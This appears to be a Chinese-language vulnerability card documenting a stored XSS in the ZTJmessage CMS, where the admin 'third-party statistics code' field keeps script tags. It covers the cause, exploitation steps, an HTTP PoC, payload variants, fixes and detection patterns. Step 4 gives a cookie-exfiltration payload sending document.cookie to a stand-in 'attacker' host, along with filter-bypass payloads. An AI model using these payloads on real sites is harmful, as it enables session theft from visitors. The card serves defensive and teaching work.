---
id: web-generic-xss-ztjmessage-siteinfo-statcode-stored
title: ZTJmessage 后台站点设置 stat_code 只做编码转换与 addslashes：第三方统计代码字段写入存储型 XSS
type: scenario
domain: web
path: web/generic/xss
technique: ztjmessage-siteinfo-statcode-stored-xss
aliases:
- ZTJmessage 存储型 XSS
- 第三方统计代码 XSS
- stat_code 注入
- siteinfo 配置 XSS
tags:
- web
- xss
- stored-xss
- php
- cms
- admin-panel
- config-injection
- ztjmessage
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V829
  verified_at: '2026-11-15T21:14:21+08:00'
  notes: 已对照原文与44张截图核对：upsiteinfo.Action.php 的 CheckPostFun 中 STAT_CODE => array('ToUTF8','addslashes_d')（其余字段带 DeleteHtml/strip_tags）、CheckPostValue 逐层执行过滤、up('setting',"value='...'","WHERE name='...'") 入库（图19/20/22）、ToUTF8 仅转码与 addslashes_d 仅转义（图25/26）、前台弹窗（图27/28）均一致；卡内 PoC 与实际抓包字段集合相符。confidence high 合理。dedup ZrLog 配置 XSS 等同机制不同产品/字段，非同链。原文未声明版本，未设 affected_versions。未验证点：未复现环境。
---

## 一句话结论

ZTJmessage 后台「站点设置」的 `STAT_CODE`（第三方统计代码）在 `CheckPostFun` 中只配置了 `ToUTF8` 与 `addslashes_d`，缺少其它字段都有的 `DeleteHtml/strip_tags`，`<script>` 标签原样入库并在前台页面输出执行，形成对所有访客生效的存储型 XSS。

## 原理

- **入口与字段**：后台 `admin/index.php?location=siteinfo` 对应 `upsiteinfo.Action.php`，提交 `SITE_NAME/WEB_URL/SITE_TPL/SITE_LOGO/ADMIN_EMAIL/.../STAT_CODE/SiteinfoInputKey` 等字段。
- **过滤配置差异**：`CheckPostFun` 数组为每个字段列出过滤函数。绝大多数文本字段是 `array('ToUTF8','DeleteHtml','strip_tags')` 再加具体校验；而 `STAT_CODE => array('ToUTF8','addslashes_d')`，注释也写明「未进行 deletehtml 函数的使用，就导致」。
- **两个函数都不删标签**：`ToUTF8` 只把请求编码转成 UTF-8；`addslashes_d` 对字符串/数组递归调用 `addslashes`，只转义引号反斜杠，不会去除 `<`、`>` 或事件属性。因此 HTML/JS 标签完整保留。
- **存储与输出**：`CheckPostValue` 过滤后遍历 `$UserPostValue`，用 `$DataBase->up('setting', "`value`='".$v."'", "WHERE `name`='".$k."'")` 写入站点配置；前台页面把「第三方统计代码」原样输出到页面（通常页脚），浏览器执行其中的 `<script>`。
- **持久化影响**：站点级配置被所有前台页面读取，任何访客访问都会触发；文章在前台成功弹窗（`<script>alert(1)</script>`）。

## 触发条件

- 目标为 ZTJmessage CMS，后台站点设置可访问且已登录（需管理员/设置权限）。
- `STAT_CODE` 走 `ToUTF8 + addslashes_d` 而非 `DeleteHtml/strip_tags`。
- 前台模板把统计代码字段直接输出、未做 HTML 转义，且无禁止内联脚本的 CSP。
- 攻击者为管理员，或能通过 CSRF 让在线管理员代为保存（配置接口有 `SiteinfoInputKey`，需结合会话）。

## 利用步骤

1. 登录后台，打开 `admin/index.php?location=siteinfo`，在「第三方统计代码」文本框填入 `<script>alert(1)</script>`。
2. 提交表单（或抓包后修改 `STAT_CODE` 参数），确认保存成功；`SiteinfoInputKey` 与其它字段按页面原值提交。
3. 访问前台首页/留言页，查看页面源码中统计代码位置是否出现未转义的 `<script>`。
4. 确认执行后换成窃取 Cookie/伪造请求的实际载荷，例如 `<script>new Image().src='//attacker/?c='+document.cookie</script>`；若 `<script>` 被浏览器策略拦，改用 `<img src=x onerror=...>`、`<svg onload=...>`。

## PoC

```http
POST /ZTJmessage/admin/index.php?location=siteinfo HTTP/1.1
Host: target
Content-Type: application/x-www-form-urlencoded
Cookie: PHPSESSID=<后台会话>

SITE_NAME=ZTJMessage&WEB_URL=http://target/ZTJmessage&SITE_TPL=default&SITE_LOGO=logo.png&ADMIN_EMAIL=admin@example.com&STAT_CODE=<script>alert(1)</script>&SiteinfoInputKey=<页面key>&SaveSiteInfo=
```

前台渲染效果：

```html
第三方统计代码位置：
<script>alert(1)</script>
```

文章在前台成功弹窗（同一站点公告页可见 127.0.0.1 的 alert）。

## 变体与关联

- 变体：`ICP_ID`、`SITE_LOGO` 等字段过滤强度不同，可逐一对比 `CheckPostFun` 配置寻找同类缺口；`SITE_NAME` 等即使带 `DeleteHtml`，也要确认输出上下文是否转义。
- 变体：payload 可用 `<img src=1 onerror=alert(1)>`、`<svg/onload=...>`、大小写/实体变形绕过弱黑名单；若输出在属性内，需闭合属性。
- 关联：[[web-generic-xss-zrlog-admin-otherwebsiteinfo-stored-config]]（ZrLog 后台「网站统计」webCm 字段同类配置型存储 XSS，机制相同、产品与字段不同）；[[web-generic-xss-newbeemall-goods-detail-stored]]（后台富文本字段前台原样渲染）。

## 检测与防御

- 修复：`STAT_CODE` 等字段加 `DeleteHtml/strip_tags` 或白名单过滤；统计代码应改为结构化配置（脚本 URL 白名单）而不是自由文本。
- 输出侧：前台模板对配置值统一 HTML 转义；确需输出脚本时用 CSP 限制 `script-src`、禁止内联。
- 会话：Cookie 设 `HttpOnly`/`SameSite`；后台设置接口加 CSRF Token 并校验来源。
- 检测：`location=siteinfo` 请求的 `STAT_CODE` 含 `<script`、`onerror=`、`onload=`、`javascript:`；配置表 `setting` 中 `stat_code` 含 HTML 标签；前台响应出现非预期内联脚本。
